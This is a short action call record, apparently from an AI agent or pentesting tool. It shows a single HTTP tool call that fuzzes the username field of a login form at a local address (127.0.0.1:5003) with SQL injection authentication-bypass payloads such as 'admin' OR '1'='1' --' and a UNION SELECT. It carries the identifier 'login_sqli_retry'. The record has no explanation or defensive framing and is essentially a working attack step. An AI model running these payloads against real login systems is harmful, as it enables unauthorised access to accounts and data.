# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":\"{{params(u)}}\",\"password\":\"x\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"max-body-size":600,"method":"POST","timeout":10,"url":"http://127.0.0.1:5003/login","variables":{"u":["admin' --","admin' OR '1'='1' --","admin' OR 1=1 --","' OR 1=1 --","admin'/*","admin' OR '1'='1","admin\") OR 1=1 --","admin' UNION SELECT 1,2 --"]}},"identifier":"login_sqli_retry"}
```

